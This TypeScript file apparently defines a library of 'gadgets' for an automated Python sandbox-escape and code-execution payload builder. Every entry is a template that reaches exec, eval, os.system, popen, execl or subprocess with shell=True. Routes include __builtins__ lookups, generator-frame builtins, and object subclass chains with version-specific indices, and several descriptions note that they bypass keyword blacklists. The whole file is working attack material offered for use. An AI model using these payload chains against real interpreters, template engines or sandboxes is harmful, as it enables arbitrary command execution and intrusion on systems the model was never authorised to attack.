import type { Gadget } from '../types';

export const executeGadgets: Gadget[] = [
  // === Direct execution (no dependencies) ===
  {
    id: 'execute_exec_direct',
    description: 'exec(code) — simplest RCE, no deps',
    produces: 'execute',
    requires: {},
    template: 'exec({userCode})',
    priority: 0,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'execute_eval_direct',
    description: 'eval(code) — evaluate expression',
    produces: 'execute',
    requires: {},
    template: 'eval({userCode})',
    priority: 1,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'execute_compile_exec',
    description: 'compile(code, "", "exec") then exec() — multi-step bypass',
    produces: 'execute',
    requires: {},
    template: "exec(compile({userCode}, '', 'exec'))",
    priority: 3,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'execute_breakpoint',
    description: 'breakpoint() — drops into pdb, interactive eval',
    produces: 'execute',
    requires: {},
    template: 'breakpoint()',
    priority: 4,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },

  // === Execution via __builtins__ ===
  {
    id: 'execute_builtins_exec',
    description: "builtins['exec'](code)",
    produces: 'execute',
    requires: { builtins: 'builtins' },
    template: "{builtins}['exec']({userCode})",
    priority: 0,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'execute_builtins_eval',
    description: "builtins['eval'](code)",
    produces: 'execute',
    requires: { builtins: 'builtins' },
    template: "{builtins}['eval']({userCode})",
    priority: 0,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'execute_builtins_exec_dict',
    description: "builtins.__dict__['exec'](code)",
    produces: 'execute',
    requires: { builtins: 'builtins' },
    template: "{builtins}.__dict__['exec']({userCode})",
    priority: 1,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'execute_builtins_eval_dict',
    description: "builtins.__dict__['eval'](code)",
    produces: 'execute',
    requires: { builtins: 'builtins' },
    template: "{builtins}.__dict__['eval']({userCode})",
    priority: 1,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'execute_builtins_exec_module',
    description: 'builtins.exec(code) — attribute syntax variant',
    produces: 'execute',
    requires: { builtins: 'builtins' },
    template: '{builtins}.exec({userCode})',
    priority: 0,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'execute_builtins_eval_module',
    description: 'builtins.eval(code)',
    produces: 'execute',
    requires: { builtins: 'builtins' },
    template: '{builtins}.eval({userCode})',
    priority: 1,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },

  // === Execution via os module ===
  {
    id: 'execute_os_system',
    description: 'os.system(code)',
    produces: 'execute',
    requires: { os: 'os_module' },
    template: '{os}.system({userCode})',
    priority: 0,
  },
  {
    id: 'execute_os_popen',
    description: 'os.popen(code).read() — captures stdout',
    produces: 'execute',
    requires: { os: 'os_module' },
    template: '{os}.popen({userCode}).read()',
    priority: 1,
  },
  {
    id: 'execute_os_execl',
    description: "os.execl('/bin/sh', 'sh', '-c', code)",
    produces: 'execute',
    requires: { os: 'os_module' },
    template: "{os}.execl('/bin/sh', 'sh', '-c', {userCode})",
    priority: 3,
  },
  {
    id: 'execute_one_liner_os_system',
    description: 'Import os inline then system(code) — no pre-loaded os dep',
    produces: 'execute',
    requires: { builtins: 'builtins' },
    template: "{builtins}['__import__']('os').system({userCode})",
    priority: 2,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },

  // === Execution via subprocess module ===
  {
    id: 'execute_subprocess_check_output',
    description: 'subprocess.check_output(code, shell=True)',
    produces: 'execute',
    requires: { subprocess: 'subprocess_module' },
    template: "{subprocess}.check_output({userCode}, shell=True)",
    priority: 1,
  },
  {
    id: 'execute_subprocess_popen',
    description: 'subprocess.Popen(code, shell=True).communicate()',
    produces: 'execute',
    requires: { subprocess: 'subprocess_module' },
    template: "{subprocess}.Popen({userCode}, shell=True).communicate()",
    priority: 2,
  },
  {
    id: 'execute_subprocess_call',
    description: 'subprocess.call(code, shell=True)',
    produces: 'execute',
    requires: { subprocess: 'subprocess_module' },
    template: "{subprocess}.call({userCode}, shell=True)",
    priority: 1,
  },
  {
    id: 'execute_subprocess_run',
    description: 'subprocess.run(code, shell=True)',
    produces: 'execute',
    requires: { subprocess: 'subprocess_module' },
    template: "{subprocess}.run({userCode}, shell=True)",
    priority: 2,
  },
  {
    id: 'execute_one_liner_subprocess_call',
    description: 'Import subprocess inline then call(code, shell=True)',
    produces: 'execute',
    requires: { builtins: 'builtins' },
    template: "{builtins}['__import__']('subprocess').call({userCode}, shell=True)",
    priority: 2,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },

  // === Execution via subclass chain directly ===
  {
    id: 'execute_subclass_exec',
    description: 'subclass → __globals__ → builtins → exec(code)',
    produces: 'execute',
    requires: { base: 'class_obj' },
    template: "{base}.__class__.__bases__[0].__subclasses__()[40].__init__.__globals__['__builtins__']['exec']({userCode})",
    priority: 5,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'execute_subclass_eval',
    description: 'subclass → __globals__ → builtins → eval(code)',
    produces: 'execute',
    requires: { base: 'class_obj' },
    template: "{base}.__class__.__bases__[0].__subclasses__()[40].__init__.__globals__['__builtins__']['eval']({userCode})",
    priority: 5,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'execute_subclass_os_system',
    description: 'subclass → import os → system(code) — all from class_obj',
    produces: 'execute',
    requires: { base: 'class_obj' },
    template: "{base}.__class__.__bases__[0].__subclasses__()[40].__init__.__globals__['__builtins__']['__import__']('os').system({userCode})",
    priority: 6,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'execute_subclass_import_os_popen',
    description: 'subclass → import os → popen(code).read() — all from class_obj',
    produces: 'execute',
    requires: { base: 'class_obj' },
    template: "{base}.__class__.__bases__[0].__subclasses__()[40].__init__.__globals__['__builtins__']['__import__']('os').popen({userCode}).read()",
    priority: 6,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'execute_subclass_os_execl',
    description: 'subclass → import os → execl("/bin/sh", "sh", "-c", code) — all from class_obj',
    produces: 'execute',
    requires: { base: 'class_obj' },
    template: "{base}.__class__.__bases__[0].__subclasses__()[40].__init__.__globals__['__builtins__']['__import__']('os').execl('/bin/sh', 'sh', '-c', {userCode})",
    priority: 7,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'execute_subclass_import_subprocess_call',
    description: 'subclass → import subprocess → call(code, shell=True) — all from class_obj',
    produces: 'execute',
    requires: { base: 'class_obj' },
    template: "{base}.__class__.__bases__[0].__subclasses__()[40].__init__.__globals__['__builtins__']['__import__']('subprocess').call({userCode}, shell=True)",
    priority: 7,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },

  // === One-liner execution (inline import via builtins) ===
  {
    id: 'execute_one_liner_os_popen',
    description: "builtins['__import__']('os').popen(code).read() — one-liner popen with output",
    produces: 'execute',
    requires: { builtins: 'builtins' },
    template: "{builtins}['__import__']('os').popen({userCode}).read()",
    priority: 2,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'execute_one_liner_subprocess_run',
    description: "builtins['__import__']('subprocess').run(code, shell=True) — one-liner subprocess.run",
    produces: 'execute',
    requires: { builtins: 'builtins' },
    template: "{builtins}['__import__']('subprocess').run({userCode}, shell=True)",
    priority: 2,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'execute_one_liner_subprocess_popen',
    description: "builtins['__import__']('subprocess').Popen(code, shell=True).communicate() — one-liner Popen",
    produces: 'execute',
    requires: { builtins: 'builtins' },
    template: "{builtins}['__import__']('subprocess').Popen({userCode}, shell=True).communicate()",
    priority: 3,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'execute_one_liner_subprocess_check_output',
    description: "builtins['__import__']('subprocess').check_output(code, shell=True) — one-liner check_output",
    produces: 'execute',
    requires: { builtins: 'builtins' },
    template: "{builtins}['__import__']('subprocess').check_output({userCode}, shell=True)",
    priority: 2,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'execute_one_liner_os_execl',
    description: "builtins['__import__']('os').execl('/bin/sh', 'sh', '-c', code) — one-liner execl",
    produces: 'execute',
    requires: { builtins: 'builtins' },
    template: "{builtins}['__import__']('os').execl('/bin/sh', 'sh', '-c', {userCode})",
    priority: 3,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },

  // === Self-contained no-builtins gadgets (no deps required) ===
  {
    id: 'execute_gen_frame_exec',
    description: '(a for a in ()).gi_frame.f_builtins[\'exec\']({userCode}) — generator frame builtins recovery to exec',
    produces: 'execute',
    requires: {},
    template: "(a for a in ()).gi_frame.f_builtins['exec']({userCode})",
    priority: 5,
  },
  {
    id: 'execute_gen_frame_eval',
    description: '(a for a in ()).gi_frame.f_builtins[\'eval\']({userCode}) — generator frame builtins to eval',
    produces: 'execute',
    requires: {},
    template: "(a for a in ()).gi_frame.f_builtins['eval']({userCode})",
    priority: 5,
  },
  {
    id: 'execute_gen_frame_import_os_system',
    description: '(a for a in ()).gi_frame.f_builtins[\'__import__\'](\'os\').system({userCode}) — gen frame builtins, import os, system',
    produces: 'execute',
    requires: {},
    template: "(a for a in ()).gi_frame.f_builtins['__import__']('os').system({userCode})",
    priority: 6,
  },
  {
    id: 'execute_gen_frame_import_subprocess_call',
    description: '(a for a in ()).gi_frame.f_builtins[\'__import__\'](\'subprocess\').call({userCode}, shell=True) — gen frame builtins, import subprocess, call',
    produces: 'execute',
    requires: {},
    template: "(a for a in ()).gi_frame.f_builtins['__import__']('subprocess').call({userCode}, shell=True)",
    priority: 6,
  },
  {
    id: 'execute_self_list_subclass_exec',
    description: '[].__class__.__bases__[0].__subclasses__()[133].__init__.__globals__[\'__builtins__\'][\'exec\']({userCode}) — list subclass chain to exec',
    produces: 'execute',
    requires: {},
    template: "[].__class__.__bases__[0].__subclasses__()[133].__init__.__globals__['__builtins__']['exec']({userCode})",
    priority: 8,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'execute_self_str_subclass_exec',
    description: '\'\'.__class__.__bases__[0].__subclasses__()[133].__init__.__globals__[\'__builtins__\'][\'exec\']({userCode}) — string subclass chain to exec',
    produces: 'execute',
    requires: {},
    template: "''.__class__.__bases__[0].__subclasses__()[133].__init__.__globals__['__builtins__']['exec']({userCode})",
    priority: 8,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'execute_self_list_subclass_os_system',
    description: '[].__class__.__bases__[0].__subclasses__()[133].__init__.__globals__[\'__builtins__\'][\'__import__\'](\'os\').system({userCode}) — list subclass to os.system',
    produces: 'execute',
    requires: {},
    template: "[].__class__.__bases__[0].__subclasses__()[133].__init__.__globals__['__builtins__']['__import__']('os').system({userCode})",
    priority: 10,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'execute_self_str_subclass_os_system',
    description: '\'\'.__class__.__bases__[0].__subclasses__()[133].__init__.__globals__[\'__builtins__\'][\'__import__\'](\'os\').system({userCode}) — string subclass to os.system',
    produces: 'execute',
    requires: {},
    template: "''.__class__.__bases__[0].__subclasses__()[133].__init__.__globals__['__builtins__']['__import__']('os').system({userCode})",
    priority: 10,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'execute_subclass_os_system_direct_133',
    description: '{base}.__class__.__bases__[0].__subclasses__()[133].__init__.__globals__[\'system\']({userCode}) — subclass direct to os.system, bypasses __builtins__',
    produces: 'execute',
    requires: { base: 'class_obj' },
    template: "{base}.__class__.__bases__[0].__subclasses__()[133].__init__.__globals__['system']({userCode})",
    priority: 6,
  },
  {
    id: 'execute_subclass_os_system_direct_142',
    description: '{base}.__class__.__bases__[0].__subclasses__()[142].__init__.__globals__[\'system\']({userCode}) — subclass direct to os.system, bypasses __builtins__ (index 142)',
    produces: 'execute',
    requires: { base: 'class_obj' },
    template: "{base}.__class__.__bases__[0].__subclasses__()[142].__init__.__globals__['system']({userCode})",
    priority: 6,
  },
  {
    id: 'execute_subclass_os_system_direct_158',
    description: '{base}.__class__.__bases__[0].__subclasses__()[158].__init__.__globals__[\'system\']({userCode}) — subclass direct to os.system, bypasses __builtins__ (index 158, Python 3.11+)',
    produces: 'execute',
    requires: { base: 'class_obj' },
    template: "{base}.__class__.__bases__[0].__subclasses__()[158].__init__.__globals__['system']({userCode})",
    priority: 6,
    minPython: '3.11',
  },
  {
    id: 'execute_subclass_os_system_direct_160',
    description: '{base}.__class__.__bases__[0].__subclasses__()[160].__init__.__globals__[\'system\']({userCode}) — subclass direct to os.system, bypasses __builtins__ (index 160, Python 3.11+)',
    produces: 'execute',
    requires: { base: 'class_obj' },
    template: "{base}.__class__.__bases__[0].__subclasses__()[160].__init__.__globals__['system']({userCode})",
    priority: 6,
    minPython: '3.11',
  },
  {
    id: 'execute_subclass_os_popen_direct_133',
    description: '{base}.__class__.__bases__[0].__subclasses__()[133].__init__.__globals__[\'popen\']({userCode}).read() — subclass direct to os.popen, bypasses __builtins__',
    produces: 'execute',
    requires: { base: 'class_obj' },
    template: "{base}.__class__.__bases__[0].__subclasses__()[133].__init__.__globals__['popen']({userCode}).read()",
    priority: 7,
  },
  {
    id: 'execute_subclass_os_popen_direct_142',
    description: '{base}.__class__.__bases__[0].__subclasses__()[142].__init__.__globals__[\'popen\']({userCode}).read() — subclass direct to os.popen, bypasses __builtins__ (index 142)',
    produces: 'execute',
    requires: { base: 'class_obj' },
    template: "{base}.__class__.__bases__[0].__subclasses__()[142].__init__.__globals__['popen']({userCode}).read()",
    priority: 7,
  },
  {
    id: 'execute_subclass_os_popen_direct_158',
    description: '{base}.__class__.__bases__[0].__subclasses__()[158].__init__.__globals__[\'popen\']({userCode}).read() — subclass direct to os.popen, bypasses __builtins__ (index 158, Python 3.11+)',
    produces: 'execute',
    requires: { base: 'class_obj' },
    template: "{base}.__class__.__bases__[0].__subclasses__()[158].__init__.__globals__['popen']({userCode}).read()",
    priority: 7,
    minPython: '3.11',
  },
  {
    id: 'execute_subclass_os_popen_direct_160',
    description: '{base}.__class__.__bases__[0].__subclasses__()[160].__init__.__globals__[\'popen\']({userCode}).read() — subclass direct to os.popen, bypasses __builtins__ (index 160, Python 3.11+)',
    produces: 'execute',
    requires: { base: 'class_obj' },
    template: "{base}.__class__.__bases__[0].__subclasses__()[160].__init__.__globals__['popen']({userCode}).read()",
    priority: 7,
    minPython: '3.11',
  },

  // === Multi-dependency gadgets (require builtins + os_module) ===
  // These exercise the cartesian product path in the resolver and enable
  // combined privilege (builtins for secure eval, os for command execution)
  {
    id: 'execute_builtins_eval_os_popen',
    description: '{builtins}[\'eval\']({os}.popen({userCode}).read()) — eval the output of an os command (needs builtins + os)',
    produces: 'execute',
    requires: { builtins: 'builtins', os: 'os_module' },
    template: "{builtins}['eval']({os}.popen({userCode}).read())",
    priority: 3,
  },
  {
    id: 'execute_builtins_exec_os_popen',
    description: '{builtins}[\'exec\']({os}.popen({userCode}).read()) — exec the output of an os command (needs builtins + os)',
    produces: 'execute',
    requires: { builtins: 'builtins', os: 'os_module' },
    template: "{builtins}['exec']({os}.popen({userCode}).read())",
    priority: 3,
  },
];
